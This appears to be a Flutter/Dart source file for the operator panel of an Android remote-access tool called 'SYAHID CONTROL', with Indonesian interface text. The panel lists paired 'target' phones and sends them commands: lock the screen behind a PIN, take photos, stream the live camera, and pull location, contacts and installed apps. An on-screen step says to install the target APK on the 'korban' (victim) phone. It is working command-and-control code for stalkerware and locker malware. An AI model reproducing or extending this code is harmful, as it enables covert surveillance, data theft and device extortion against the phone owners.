// admin_control.dart — NEO-BRUTALISM COLORFUL (FULL)
// ✅ Logika Socket.io, API, SharedPreferences, VideoPlayer UTUH 100%
// ✅ Fix: potensi crash substring(0,6) & substring(0,15) → helper _safeId
import 'dart:convert';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:http/http.dart' as http;
import 'package:socket_io_client/socket_io_client.dart' as IO;
import 'package:shared_preferences/shared_preferences.dart';
import 'package:video_player/video_player.dart';
import 'urlpanel/constants.dart';

class _C {
  static const bg      = Color(0xFFF4F4F0);
  static const white   = Color(0xFFFFFFFF);
  static const black   = Color(0xFF000000);
  static const yellow  = Color(0xFFFFD600);
  static const green   = Color(0xFF00E676);
  static const pink    = Color(0xFFFF4081);
  static const blue    = Color(0xFF2979FF);
  static const cyan    = Color(0xFF00E5FF);
  static const red     = Color(0xFFFF1744);
  static const purple  = Color(0xFF7C4DFF);
}

/// Helper: ambil substring aman (tidak crash kalau string pendek).
String _safeId(String value, int maxLen) {
  if (value.isEmpty) return '-';
  return value.length <= maxLen ? value : value.substring(0, maxLen);
}

class AdminPanel extends StatefulWidget {
  final String sessionKey;
  const AdminPanel({super.key, required this.sessionKey});

  @override
  State<AdminPanel> createState() => _AdminPanelState();
}

class _AdminPanelState extends State<AdminPanel> {
  List<dynamic> targets = [];
  String? selectedTargetId;
  late IO.Socket socket;

  String deviceId = "";
  String permanentAdminId = "";
  bool isLoadingDeviceId = true;

  late VideoPlayerController _videoController;
  bool _isVideoInitialized = false;

  final TextEditingController lockPinCtrl =
      TextEditingController(text: "123");
  final TextEditingController lockMsgCtrl = TextEditingController(
      text: "🔒 SYSTEM LOCKED 🔒\nEnter PIN to unlock");
  final TextEditingController chatMsgCtrl = TextEditingController();

  @override
  void initState() {
    super.initState();
    _initVideo();
    loadPermanentAdminId();
    fetchTargets();
    initSocket();
  }

  void _initVideo() {
    _videoController =
        VideoPlayerController.asset('assets/videos/banner.mp4')
          ..initialize().then((_) {
            setState(() {
              _isVideoInitialized = true;
            });
            _videoController.setLooping(true);
            _videoController.setVolume(0.0);
            _videoController.play();
          }).catchError((e) {
            debugPrint('Error loading video: $e');
          });
  }

  Future<void> loadPermanentAdminId() async {
    SharedPreferences prefs = await SharedPreferences.getInstance();
    String? savedPermanentId = prefs.getString('permanent_admin_id');

    if (savedPermanentId != null && savedPermanentId.isNotEmpty) {
      setState(() {
        permanentAdminId = savedPermanentId;
        deviceId = _safeId(savedPermanentId.toUpperCase(), 15);
        isLoadingDeviceId = false;
      });
      debugPrint('[!] Loaded Admin ID: $permanentAdminId');
    } else {
      final fallback = widget.sessionKey;
      setState(() {
        permanentAdminId = fallback;
        deviceId = _safeId(fallback.toUpperCase(), 15);
        isLoadingDeviceId = false;
      });
      debugPrint('[!] WARNING: No admin ID found, using session key');
    }
  }

  void initSocket() {
    socket = IO.io(kServerBaseUrl, {
      'transports': ['websocket'],
      'query': {'type': 'admin'}
    });
    socket.connect();
    socket.onConnect((_) => debugPrint('Admin socket connected'));
    socket.on('response_update', (data) {
      if (!mounted) return;
      ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(
          content: Text('Response: ${data['cmd']}',
              style: const TextStyle(
                  fontFamily: 'ShareTechMono',
                  fontWeight: FontWeight.bold,
                  color: _C.black)),
          duration: const Duration(seconds: 2),
          backgroundColor: _C.yellow,
          shape: const RoundedRectangleBorder(
            borderRadius: BorderRadius.zero,
            side: BorderSide(color: _C.black, width: 3),
          ),
        ),
      );
    });
    socket.on('new_target', (data) {
      fetchTargets();
    });
  }

  Future<void> fetchTargets() async {
    final res = await http.get(
      Uri.parse(
          '$kServerBaseUrl/api/list-targets-by-admin?admin_id=$permanentAdminId'),
    );
    if (res.statusCode == 200) {
      if (mounted) setState(() => targets = jsonDecode(res.body));
    } else {
      final res2 = await http.get(Uri.parse('$kServerBaseUrl/api/list-targets'));
      if (res2.statusCode == 200) {
        final allTargets = jsonDecode(res2.body);
        final myTargets = allTargets
            .where((t) => t['admin_owner'] == permanentAdminId)
            .toList();
        if (mounted) setState(() => targets = myTargets);
      }
    }
  }

  void copyDeviceIdToClipboard() {
    Clipboard.setData(ClipboardData(text: deviceId));
    ScaffoldMessenger.of(context).showSnackBar(
      SnackBar(
        content: const Text('✅ ID Pairing disalin!',
            style: TextStyle(
                fontFamily: 'ShareTechMono',
                fontWeight: FontWeight.bold,
                color: _C.black)),
        duration: const Duration(seconds: 1),
        backgroundColor: _C.green,
        shape: const RoundedRectangleBorder(
          borderRadius: BorderRadius.zero,
          side: BorderSide(color: _C.black, width: 3),
        ),
      ),
    );
  }

  void sendCommand(String command, {String extra = ''}) {
    if (selectedTargetId == null) {
      ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(
          content: const Text('Pilih target dulu!',
              style: TextStyle(
                  fontFamily: 'ShareTechMono',
                  fontWeight: FontWeight.bold,
                  color: _C.black)),
          backgroundColor: _C.yellow,
          shape: const RoundedRectangleBorder(
            borderRadius: BorderRadius.zero,
            side: BorderSide(color: _C.black, width: 3),
          ),
        ),
      );
      return;
    }
    socket.emit('send_command', {
      'targetId': selectedTargetId,
      'command': command,
      'extra': extra
    });
    http.post(Uri.parse('$kServerBaseUrl/api/send-command'),
        headers: {'Content-Type': 'application/json'},
        body: jsonEncode({
          'id': selectedTargetId,
          'command': command,
          'extra': extra
        }));
    ScaffoldMessenger.of(context).showSnackBar(
      SnackBar(
        content: Text('✅ $command -> $selectedTargetId',
            style: const TextStyle(
                fontFamily: 'ShareTechMono',
                fontWeight: FontWeight.bold,
                color: _C.black)),
        backgroundColor: _C.green,
        shape: const RoundedRectangleBorder(
          borderRadius: BorderRadius.zero,
          side: BorderSide(color: _C.black, width: 3),
        ),
      ),
    );
  }

  int getOnlineCount() {
    return targets.where((t) => t['online'] == true).length;
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: _C.bg,
      appBar: AppBar(
        title: const Text(
          'SYAHID CONTROL',
          style: TextStyle(
            color: _C.black,
            fontWeight: FontWeight.w900,
            fontFamily: 'Orbitron',
            letterSpacing: 1.5,
          ),
        ),
        backgroundColor: _C.white,
        elevation: 0,
        shape: const Border(bottom: BorderSide(color: _C.black, width: 4)),
        iconTheme: const IconThemeData(color: _C.black),
        actions: [
          IconButton(
            onPressed: fetchTargets,
            icon: const Icon(Icons.refresh, color: _C.black),
          ),
        ],
      ),
      body: Stack(
        children: [
          Positioned.fill(
            child: _isVideoInitialized
                ? FittedBox(
                    fit: BoxFit.cover,
                    child: SizedBox(
                      width: _videoController.value.size.width,
                      height: _videoController.value.size.height,
                      child: VideoPlayer(_videoController),
                    ),
                  )
                : Container(color: _C.bg),
          ),
          Positioned.fill(
            child: Container(color: Colors.black.withOpacity(0.4)),
          ),
          SingleChildScrollView(
            padding: const EdgeInsets.all(16),
            child: Column(
              crossAxisAlignment: CrossAxisAlignment.start,
              children: [
                _buildOnlineStatusCard(),
                const SizedBox(height: 16),
                _buildDeviceDashboardCard(),
                const SizedBox(height: 16),
                _buildIdPairingCard(),
                const SizedBox(height: 16),
                _buildConnectedDevicesSection(),
              ],
            ),
          ),
        ],
      ),
    );
  }

  Widget _buildOnlineStatusCard() {
    int onlineCount = getOnlineCount();
    return Container(
      padding: const EdgeInsets.all(16),
      decoration: BoxDecoration(
        color: _C.white,
        border: Border.all(color: _C.black, width: 4),
        boxShadow: [
          BoxShadow(
            color: onlineCount > 0 ? _C.green : Colors.black54,
            offset: const Offset(6, 6),
          ),
        ],
      ),
      child: Row(
        children: [
          Container(
            width: 14,
            height: 14,
            decoration: BoxDecoration(
              color: onlineCount > 0 ? _C.green : Colors.black54,
              shape: BoxShape.circle,
              border: Border.all(color: _C.black, width: 2),
            ),
          ),
          const SizedBox(width: 12),
          Text(
            onlineCount > 0 ? "ONLINE" : "OFFLINE",
            style: const TextStyle(
              color: _C.black,
              fontSize: 16,
              letterSpacing: 1,
              fontFamily: 'Orbitron',
              fontWeight: FontWeight.w900,
            ),
          ),
          const Spacer(),
          Text(
            "$onlineCount Device Terhubung",
            style: const TextStyle(
              color: Colors.black54,
              fontSize: 12,
              fontFamily: 'ShareTechMono',
              fontWeight: FontWeight.bold,
            ),
          ),
        ],
      ),
    );
  }

  Widget _buildDeviceDashboardCard() {
    final shortId = _safeId(permanentAdminId, 6);
    return Container(
      padding: const EdgeInsets.all(20),
      decoration: BoxDecoration(
        color: _C.white,
        border: Border.all(color: _C.black, width: 4),
        boxShadow: const [
          BoxShadow(color: _C.blue, offset: Offset(6, 6)),
        ],
      ),
      child: Column(
        crossAxisAlignment: CrossAxisAlignment.start,
        children: [
          Row(
            children: [
              const Icon(Icons.dashboard, color: _C.black, size: 24),
              const SizedBox(width: 12),
              const Text(
                "DEVICE DASHBOARD",
                style: TextStyle(
                  color: _C.black,
                  fontSize: 15,
                  letterSpacing: 1,
                  fontFamily: 'Orbitron',
                  fontWeight: FontWeight.w900,
                ),
              ),
              const Spacer(),
              Container(
                padding:
                    const EdgeInsets.symmetric(horizontal: 12, vertical: 4),
                decoration: BoxDecoration(
                  color: _C.blue,
                  border: Border.all(color: _C.black, width: 2),
                ),
                child: Text(
                  "@$shortId",
                  style: const TextStyle(
                      color: _C.white,
                      fontSize: 12,
                      fontFamily: 'Orbitron',
                      fontWeight: FontWeight.bold),
                ),
              ),
            ],
          ),
          const SizedBox(height: 20),
          Row(
            mainAxisAlignment: MainAxisAlignment.spaceBetween,
            children: [
              _buildStatItem(
                  Icons.link, "TOTAL", "${targets.length}", _C.yellow),
              _buildStatItem(Icons.copy, "SALIN", "ID", _C.pink),
            ],
          ),
        ],
      ),
    );
  }

  Widget _buildStatItem(
      IconData icon, String label, String value, Color color) {
    return Container(
      padding: const EdgeInsets.symmetric(horizontal: 20, vertical: 12),
      decoration: BoxDecoration(
        color: color,
        border: Border.all(color: _C.black, width: 3),
      ),
      child: Column(
        children: [
          Icon(icon, color: _C.black, size: 20),
          const SizedBox(height: 4),
          Text(
            label,
            style: const TextStyle(
                color: _C.black,
                fontSize: 11,
                fontFamily: 'Orbitron',
                fontWeight: FontWeight.bold),
          ),
          Text(
            value,
            style: const TextStyle(
                color: _C.black,
                fontSize: 20,
                fontFamily: 'Orbitron',
                fontWeight: FontWeight.w900),
          ),
        ],
      ),
    );
  }

  Widget _buildIdPairingCard() {
    return GestureDetector(
      onTap: copyDeviceIdToClipboard,
      child: Container(
        padding: const EdgeInsets.all(20),
        decoration: BoxDecoration(
          color: _C.white,
          border: Border.all(color: _C.black, width: 4),
          boxShadow: const [
            BoxShadow(color: _C.pink, offset: Offset(6, 6)),
          ],
        ),
        child: Column(
          crossAxisAlignment: CrossAxisAlignment.start,
          children: [
            const Text(
              "ID PAIRING (bagikan ke target)",
              style: TextStyle(
                  color: Colors.black54,
                  fontSize: 12,
                  fontFamily: 'ShareTechMono',
                  fontWeight: FontWeight.bold),
            ),
            const SizedBox(height: 12),
            Row(
              children: [
                Expanded(
                  child: Text(
                    isLoadingDeviceId ? "Loading..." : deviceId,
                    style: const TextStyle(
                      color: _C.black,
                      fontWeight: FontWeight.w900,
                      fontSize: 20,
                      letterSpacing: 2,
                      fontFamily: 'monospace',
                    ),
                  ),
                ),
                Container(
                  padding: const EdgeInsets.all(8),
                  decoration: BoxDecoration(
                    color: _C.yellow,
                    border: Border.all(color: _C.black, width: 3),
                  ),
                  child:
                      const Icon(Icons.copy, color: _C.black, size: 20),
                ),
              ],
            ),
            const SizedBox(height: 12),
            const Text("Tap untuk menyalin ID",
                style: TextStyle(
                    color: Colors.black54,
                    fontFamily: 'ShareTechMono',
                    fontWeight: FontWeight.bold)),
          ],
        ),
      ),
    );
  }

  Widget _buildConnectedDevicesSection() {
    return Container(
      decoration: BoxDecoration(
        color: _C.white,
        border: Border.all(color: _C.black, width: 4),
        boxShadow: const [
          BoxShadow(color: _C.cyan, offset: Offset(6, 6)),
        ],
      ),
      child: Column(
        children: [
          Container(
            padding: const EdgeInsets.all(16),
            decoration: const BoxDecoration(
              border: Border(bottom: BorderSide(color: _C.black, width: 4)),
            ),
            child: Row(
              children: [
                const Icon(Icons.devices, color: _C.black),
                const SizedBox(width: 12),
                const Text("CONNECTED DEVICES",
                    style: TextStyle(
                        color: _C.black,
                        fontSize: 14,
                        fontFamily: 'Orbitron',
                        fontWeight: FontWeight.w900)),
                const Spacer(),
                Text("${targets.length} Total",
                    style: const TextStyle(
                        color: Colors.black54,
                        fontFamily: 'ShareTechMono',
                        fontWeight: FontWeight.bold)),
              ],
            ),
          ),
          targets.isEmpty
              ? _buildEmptyDevices()
              : ListView.builder(
                  shrinkWrap: true,
                  physics: const NeverScrollableScrollPhysics(),
                  itemCount: targets.length,
                  itemBuilder: (context, index) {
                    final device = targets[index];
                    final isOnline = device['online'] == true;
                    return _buildDeviceTile(device, isOnline);
                  },
                ),
          Container(
            padding: const EdgeInsets.all(16),
            decoration: const BoxDecoration(
              border: Border(top: BorderSide(color: _C.black, width: 4)),
            ),
            child: Column(
              crossAxisAlignment: CrossAxisAlignment.start,
              children: [
                const Text("Cara hubungan device:",
                    style: TextStyle(
                        color: _C.black,
                        fontSize: 13,
                        fontFamily: 'Orbitron',
                        fontWeight: FontWeight.bold)),
                const SizedBox(height: 8),
                _buildStepText("1. install APK target di HP korban"),
                _buildStepText(
                    "2. Buka APK → masukkan ID Pairing di atas"),
                _buildStepText(
                    "3. Device otomatis muncul di sini"),
              ],
            ),
          ),
        ],
      ),
    );
  }

  Widget _buildStepText(String text) {
    return Padding(
      padding: const EdgeInsets.only(bottom: 4),
      child: Text(text,
          style: const TextStyle(
              fontSize: 12,
              color: Colors.black54,
              fontFamily: 'ShareTechMono',
              fontWeight: FontWeight.bold)),
    );
  }

  Widget _buildEmptyDevices() {
    return Container(
      padding: const EdgeInsets.symmetric(vertical: 40),
      child: Column(
        children: [
          const Icon(Icons.mobile_off, color: Colors.black38, size: 48),
          const SizedBox(height: 8),
          const Text("NO DEVICES",
              style: TextStyle(
                  color: Colors.black54,
                  fontFamily: 'Orbitron',
                  fontWeight: FontWeight.bold)),
          const Text("Belum ada device terhubung",
              style: TextStyle(
                  color: Colors.black38,
                  fontSize: 12,
                  fontFamily: 'ShareTechMono',
                  fontWeight: FontWeight.bold)),
        ],
      ),
    );
  }

  Widget _buildDeviceTile(Map<String, dynamic> device, bool isOnline) {
    return Container(
      margin: const EdgeInsets.symmetric(horizontal: 16, vertical: 8),
      padding: const EdgeInsets.all(12),
      decoration: BoxDecoration(
        color: _C.white,
        border: Border.all(color: _C.black, width: 3),
        boxShadow: isOnline
            ? const [BoxShadow(color: _C.green, offset: Offset(3, 3))]
            : [],
      ),
      child: Row(
        children: [
          Container(
            width: 44,
            height: 44,
            decoration: BoxDecoration(
              color: isOnline ? _C.green : _C.white,
              border: Border.all(color: _C.black, width: 3),
            ),
            child: const Icon(Icons.phone_android, color: _C.black),
          ),
          const SizedBox(width: 12),
          Expanded(
            child: Column(
              crossAxisAlignment: CrossAxisAlignment.start,
              children: [
                Text(device['model']?.toString() ?? 'Unknown Device',
                    style: const TextStyle(
                        color: _C.black,
                        fontSize: 14,
                        fontFamily: 'Orbitron',
                        fontWeight: FontWeight.bold)),
                Row(
                  children: [
                    Container(
                        width: 8,
                        height: 8,
                        decoration: BoxDecoration(
                            color:
                                isOnline ? _C.green : Colors.black54,
                            shape: BoxShape.circle)),
                    const SizedBox(width: 6),
                    Text(isOnline ? "Online" : "Offline",
                        style: TextStyle(
                            color:
                                isOnline ? _C.green : Colors.black54,
                            fontFamily: 'ShareTechMono',
                            fontSize: 12,
                            fontWeight: FontWeight.bold)),
                  ],
                ),
              ],
            ),
          ),
          if (isOnline)
            GestureDetector(
              onTap: () {
                selectedTargetId = device['id']?.toString();
                _showCommandPanel(device);
              },
              child: Container(
                padding:
                    const EdgeInsets.symmetric(horizontal: 12, vertical: 8),
                decoration: BoxDecoration(
                  color: _C.blue,
                  border: Border.all(color: _C.black, width: 3),
                ),
                child: const Text("CONTROL",
                    style: TextStyle(
                        color: _C.white,
                        fontWeight: FontWeight.bold,
                        fontFamily: 'Orbitron',
                        fontSize: 12)),
              ),
            ),
        ],
      ),
    );
  }

  void _showCommandPanel(Map<String, dynamic> device) {
    selectedTargetId = device['id']?.toString();
    showModalBottomSheet(
      context: context,
      isScrollControlled: true,
      backgroundColor: Colors.transparent,
      builder: (context) => Container(
        height: MediaQuery.of(context).size.height * 0.8,
        decoration: const BoxDecoration(
          color: _C.bg,
          borderRadius: BorderRadius.zero,
          border: Border(top: BorderSide(color: _C.black, width: 4)),
        ),
        child: Column(
          children: [
            Container(
              padding: const EdgeInsets.all(16),
              decoration: const BoxDecoration(
                border:
                    Border(bottom: BorderSide(color: _C.black, width: 4)),
              ),
              child: Row(
                children: [
                  Container(
                    width: 44,
                    height: 44,
                    decoration: BoxDecoration(
                      color: _C.yellow,
                      border: Border.all(color: _C.black, width: 3),
                    ),
                    child:
                        const Icon(Icons.phone_android, color: _C.black),
                  ),
                  const SizedBox(width: 12),
                  Expanded(
                      child: Text(
                          device['model']?.toString() ??
                              'Unknown Device',
                          style: const TextStyle(
                              color: _C.black,
                              fontSize: 16,
                              fontFamily: 'Orbitron',
                              fontWeight: FontWeight.bold))),
                  IconButton(
                      onPressed: () => Navigator.pop(context),
                      icon:
                          const Icon(Icons.close, color: _C.black)),
                ],
              ),
            ),
            Expanded(
              child: SingleChildScrollView(
                padding: const EdgeInsets.all(16),
                child: Column(
                  children: _buildCommandGridContent(),
                ),
              ),
            ),
          ],
        ),
      ),
    );
  }

  List<Widget> _buildCommandGridContent() {
    final categories = [
      _CommandCategory('🔒 LOCK', Icons.lock_outline, _C.red, [
        _CommandItem(
            'HARD LOCK',
            () => sendCommand('hard_lock',
                extra: '${lockMsgCtrl.text}|${lockPinCtrl.text}'),
            Icons.lock),
        _CommandItem('UNLOCK', () => sendCommand('unlock'),
            Icons.lock_open),
        _CommandItem(
            'CHAT',
            () => sendCommand('chat_to_target',
                extra: chatMsgCtrl.text),
            Icons.chat),
      ]),
      _CommandCategory('📷 CAMERA', Icons.camera_alt, _C.pink, [
        _CommandItem('LIVE CAM', () => sendCommand('start_live_camera'),
            Icons.videocam),
        _CommandItem('STOP LIVE', () => sendCommand('stop_live_camera'),
            Icons.stop),
        _CommandItem('PHOTO', () => sendCommand('take_photo'),
            Icons.camera),
      ]),
      _CommandCategory('📍 DATA', Icons.data_usage, _C.cyan, [
        _CommandItem('LOCATION', () => sendCommand('get_location'),
            Icons.location_on),
        _CommandItem('CONTACTS', () => sendCommand('get_contacts'),
            Icons.contacts),
        _CommandItem('APPS', () => sendCommand('get_apps'), Icons.apps),
      ]),
      _CommandCategory('🎬 MEDIA', Icons.audiotrack, _C.purple, [
        _CommandItem('PLAY MP3', () => sendCommand('play_audio'),
            Icons.play_arrow),
        _CommandItem('STOP MP3', () => sendCommand('stop_audio'),
            Icons.stop),
      ]),
      _CommandCategory('⚙️ SYSTEM', Icons.settings, _C.yellow, [
        _CommandItem('FLASH ON', () => sendCommand('flash_strobe'),
            Icons.flash_on),
        _CommandItem('FLASH OFF', () => sendCommand('stop_strobe'),
            Icons.flash_off),
        _CommandItem('VIBRATE', () => sendCommand('vibrate_device'),
            Icons.vibration),
      ]),
    ];

    List<Widget> widgets = [];
    for (var cat in categories) {
      widgets.add(_buildCategoryCard(cat));
      widgets.add(const SizedBox(height: 14));
    }
    return widgets;
  }

  Widget _buildCategoryCard(_CommandCategory cat) {
    return Container(
      decoration: BoxDecoration(
        color: _C.white,
        border: Border.all(color: _C.black, width: 4),
        boxShadow: [BoxShadow(color: cat.color, offset: const Offset(4, 4))],
      ),
      child: Column(
        children: [
          Container(
            padding: const EdgeInsets.all(12),
            decoration: const BoxDecoration(
              border:
                  Border(bottom: BorderSide(color: _C.black, width: 4)),
            ),
            child: Row(children: [
              Icon(cat.icon, color: _C.black),
              const SizedBox(width: 8),
              Text(cat.title,
                  style: const TextStyle(
                      color: _C.black,
                      fontSize: 14,
                      fontFamily: 'Orbitron',
                      fontWeight: FontWeight.w900)),
            ]),
          ),
          Padding(
            padding: const EdgeInsets.all(12),
            child: Wrap(
              spacing: 8,
              runSpacing: 8,
              children: cat.items
                  .map((item) => _buildCommandButton(item, cat.color))
                  .toList(),
            ),
          ),
        ],
      ),
    );
  }

  Widget _buildCommandButton(_CommandItem item, Color color) {
    return GestureDetector(
      onTap: item.onPressed,
      child: Container(
        padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 10),
        decoration: BoxDecoration(
          color: color,
          border: Border.all(color: _C.black, width: 3),
        ),
        child: Row(mainAxisSize: MainAxisSize.min, children: [
          Icon(item.icon, size: 16, color: _C.black),
          const SizedBox(width: 6),
          Text(item.label,
              style: const TextStyle(
                  color: _C.black,
                  fontFamily: 'Orbitron',
                  fontSize: 11,
                  fontWeight: FontWeight.bold)),
        ]),
      ),
    );
  }

  @override
  void dispose() {
    _videoController.dispose();
    socket.disconnect();
    super.dispose();
  }
}

class _CommandCategory {
  final String title;
  final IconData icon;
  final Color color;
  final List<_CommandItem> items;
  _CommandCategory(this.title, this.icon, this.color, this.items);
}

class _CommandItem {
  final String label;
  final VoidCallback onPressed;
  final IconData icon;
  _CommandItem(this.label, this.onPressed, this.icon);
}